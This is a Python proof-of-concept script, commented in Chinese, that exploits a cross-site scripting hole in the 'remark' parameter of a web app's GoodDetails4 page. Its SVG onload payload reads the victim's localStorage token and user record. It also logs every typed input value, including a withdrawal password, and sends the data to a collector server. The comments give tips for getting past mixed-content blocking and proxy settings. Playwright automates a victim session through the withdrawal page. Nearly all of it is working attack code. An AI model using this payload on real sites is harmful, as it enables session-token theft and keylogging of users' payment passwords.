#!/usr/bin/env python3
# 目标：https://<target>/index.html#/GoodDetails4?remark=<svg onload=...>
# 前置：受害者 localStorage.token 存在（前端仅校验存在性，任意值可过）
# 外带端：本机 HTTPServer 绑定 127.0.0.1:18110（只绑回环）
# 关键坑：https 页面用 new Image() 打 http://127.0.0.1 会被当混合内容自动升级/拦截；
#         改用 fetch(url,{mode:'no-cors'}) 可直达回环 http。
#         Playwright 代理设置若写 bypass "<-loopback>" 会【取消】回环直连，应写 "127.0.0.1,localhost"。

import json, threading, time, urllib.parse, re, os
from http.server import BaseHTTPRequestHandler, HTTPServer
from playwright.sync_api import sync_playwright

TARGET = "<target-host>"; ORIGIN = "https://" + TARGET
TOKEN = "zqprobe-token-abc"; FAKE_PWD = "135790"
LISTEN = ("127.0.0.1", 18110)
received = []

class H(BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def do_GET(self):
        d = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query).get("d", [""])[0]
        received.append(d); self.send_response(204); self.end_headers()

PAYLOAD = (
  "<svg onload=\"window.__hooked=1;(function(){"
  "var B='http://127.0.0.1:18110/';"
  "function S(k,v){try{fetch(B+'e?d='+encodeURIComponent(k+'='+v+';'+Math.random()),{mode:'no-cors'}).catch(function(){})}catch(e){}}"
  "var t=null,u=null;try{t=localStorage.getItem('token')}catch(e){}"
  "try{u=localStorage.getItem('user')}catch(e){}"
  "S('token',t||'NULL');S('user',u||'NULL');"
  "window.__leak='';"
  "document.addEventListener('input',function(e){try{window.__leak+='|'+String(e.target.name||e.target.className||'anon')+'/'+String(e.target.type||'')+'='+String(e.target.value||'');S('keystroke',window.__leak);}catch(x){}},true);"
  "})()\">")

def url(remark):
    q = {"remark": remark, "title": "ctl", "pic": "data:,", "amount": "1", "type": "1"}  # 参数名取代码字面量
    return ORIGIN + "/index.html#/GoodDetails4?" + urllib.parse.urlencode(q, safe="")

srv = HTTPServer(LISTEN, H); threading.Thread(target=srv.serve_forever, daemon=True).start()

with sync_playwright() as p:
    b = p.chromium.launch(executable_path="/usr/bin/google-chrome", headless=True,
                          args=["--no-sandbox", "--disable-dev-shm-usage"])
    # 代理：bypass 必须包含回环，否则外带请求被送进代理
    ctx = b.new_context(ignore_https_errors=True, viewport={"width": 1000, "height": 1500},
                        proxy={"server": "http://<proxy>", "username": "<u>", "password": "<p>",
                               "bypass": "127.0.0.1,localhost"})
    ctx.add_init_script("try{localStorage.setItem('token','%s');localStorage.setItem('user','{\"uid\":1}')}catch(e){}" % TOKEN)
    # 零出网：除目标与回环收集端外，一切 204
    ctx.route("**/*", lambda r: r.continue_() if urllib.parse.urlparse(r.request.url).hostname in (TARGET, "127.0.0.1")
              else r.fulfill(status=204, body=""))
    pg = ctx.new_page()
    pg.goto(url(PAYLOAD), wait_until="commit", timeout=60000)
    pg.wait_for_timeout(3000)
    # hash 切到提现页（不重载），监听器应存活
    pg.evaluate("() => { location.hash = '#/WithDraw'; }")
    pg.wait_for_timeout(2500)
    pg.locator("input.q-field__native:not([readonly])").first.fill("1")
    pg.locator(".reg-btn").first.click()
    pg.wait_for_timeout(1500)
    sp = pg.locator("input.nut-input-real").first; sp.focus()
    for d in FAKE_PWD: pg.keyboard.type(d, delay=150); pg.wait_for_timeout(200)
    pg.wait_for_timeout(2500)
    b.close()
srv.shutdown()
print(json.dumps(received, ensure_ascii=False, indent=1))